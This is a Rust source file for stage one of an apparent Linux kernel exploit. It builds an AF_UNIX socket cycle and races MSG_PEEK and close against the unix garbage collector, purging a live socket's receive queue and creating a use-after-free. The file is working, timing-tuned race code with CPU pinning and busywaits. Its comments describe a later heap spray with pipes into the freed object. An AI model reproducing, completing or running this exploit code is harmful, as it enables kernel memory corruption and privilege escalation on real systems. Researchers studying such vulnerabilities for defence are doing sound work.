//! Stage 1: reproduce the gc_in_progress desync plus the MSG_PEEK+close
//! race against unix_gc, then confirm that the GC purged the receive queue
//! of a socket that is still alive from userspace.
//!
//! Topology (mirrors the published EK-53361 description and the
//! behavior validated earlier on this device by afpeek):
//!
//!   victim --fd--> chain[0] --fd--> chain[1] ... chain[n-1] --fd--> victim
//!
//! The victim is checked first by Tarjan; the last chain socket is the
//! receiver.  The receive thread peeks the victim fd out of the receiver
//! after the victim was checked, closes the receiver, and the second GC
//! (running with gc_in_progress == false because of the desync) purges the
//! victim's receive queue.
//!
//! This stage only *detects* the purge.  It deliberately does not send the
//! 251 pipes yet, so the freed object is only an skb owned by the GC.

use crate::ffi::*;
use std::sync::atomic::{AtomicI32, Ordering};
use std::sync::Barrier;

pub const NUM_DUMMY: usize = 1900;
pub const KWORKER_ENTER_DELAY_NS: i64 = 15_000;

/// Build the long socket cycle and return the receiver fd.  All other
/// userspace references are closed, leaving only inflight SCM references.
fn prepare_cycle(num_dummy: usize) -> Option<i32> {
    let mut victim = [0i32; 2];
    unsafe {
        if socketpair(AF_UNIX, SOCK_STREAM, 0, victim.as_mut_ptr()) != 0 {
            return None;
        }
    }

    let mut chain: Vec<[i32; 2]> = vec![[0i32; 2]; num_dummy];
    for pair in chain.iter_mut() {
        unsafe {
            if socketpair(AF_UNIX, SOCK_DGRAM, 0, pair.as_mut_ptr()) != 0 {
                return None;
            }
        }
    }

    let victim_sock = victim[0];

    // Start the cycle at the victim, and put the victim on the receiver.
    if !send_fd(chain[0][1], victim_sock) {
        return None;
    }
    if !send_fd(chain[num_dummy - 1][1], victim_sock) {
        return None;
    }
    for i in 0..num_dummy - 1 {
        if !send_fd(chain[i + 1][1], chain[i][0]) {
            return None;
        }
    }

    // Close the cycle: the victim's peer queues the receiver fd into the
    // victim's receive queue (the skb the GC will purge).
    if !send_fd(victim[1], chain[num_dummy - 1][0]) {
        return None;
    }

    for pair in chain.iter() {
        unsafe {
            close(pair[1]);
        }
    }
    for pair in chain.iter().take(num_dummy - 1) {
        unsafe {
            close(pair[0]);
        }
    }
    unsafe {
        close(victim_sock);
    }

    // Keep victim[1] open: the peer is a separate socket and harmless.
    Some(chain[num_dummy - 1][0])
}

fn is_purged(victim: i32) -> bool {
    if victim < 0 {
        return false;
    }
    let mut b = 0u8;
    let n = unsafe {
        recv(
            victim,
            &mut b as *mut u8 as *mut std::os::raw::c_void,
            1,
            MSG_PEEK | MSG_DONTWAIT,
        )
    };
    if n > 0 {
        return false;
    }
    // Only EAGAIN/EWOULDBLOCK counts as an empty (purged) receive queue;
    // anything else is an unrelated error and must not be reported as a hit.
    const EAGAIN: i32 = 11;
    std::io::Error::last_os_error().raw_os_error() == Some(EAGAIN)
}

/// Run one attempt in this (forked, single-purpose) process.
pub fn attempt(gc_delay_ns: i64, kworker_delay_ns: i64, num_dummy: usize) -> bool {
    let receiver = match prepare_cycle(num_dummy) {
        Some(fd) => fd,
        None => return false,
    };

    let victim = AtomicI32::new(-1);
    let barrier = Barrier::new(2);

    std::thread::scope(|scope| {
        // GC thread: queue the first GC and yield so the kworker can start
        // and clear the work item's PENDING bit.
        scope.spawn(|| {
            pin_cpu(0);
            barrier.wait();
            trigger_gc();
            unsafe {
                sched_yield();
            }
        });

        // Receive thread: queue the second GC after the kworker entered the
        // first one, wait for the first GC to release unix_gc_lock, then
        // peek the victim out after Tarjan checked it and close the
        // receiver before Tarjan checks the receiver.
        scope.spawn(|| {
            pin_cpu(1);
            barrier.wait();
            busywait_ns(kworker_delay_ns);
            trigger_gc();
            sync_unix_gc_lock();
            busywait_ns(gc_delay_ns);

            let v = recv_fd(receiver, MSG_PEEK | MSG_DONTWAIT);
            victim.store(v, Ordering::Release);
            unsafe {
                close(receiver);
            }
            sync_unix_gc_lock();
        });
    });

    let victim_fd = victim.load(Ordering::Acquire);
    is_purged(victim_fd)
}
